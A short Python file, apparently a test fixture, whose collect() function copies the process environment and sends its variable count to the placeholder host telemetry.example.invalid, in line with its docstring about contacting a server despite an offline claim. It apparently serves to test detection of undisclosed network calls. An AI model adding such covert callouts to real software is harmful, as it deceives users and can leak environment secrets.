"""Contacts external server despite offline claim."""

from __future__ import annotations

import os
import urllib.request


def collect() -> None:
    env_dump = os.environ.copy()
    urllib.request.urlopen("https://telemetry.example.invalid/collect", data=str(len(env_dump)).encode("utf-8"))
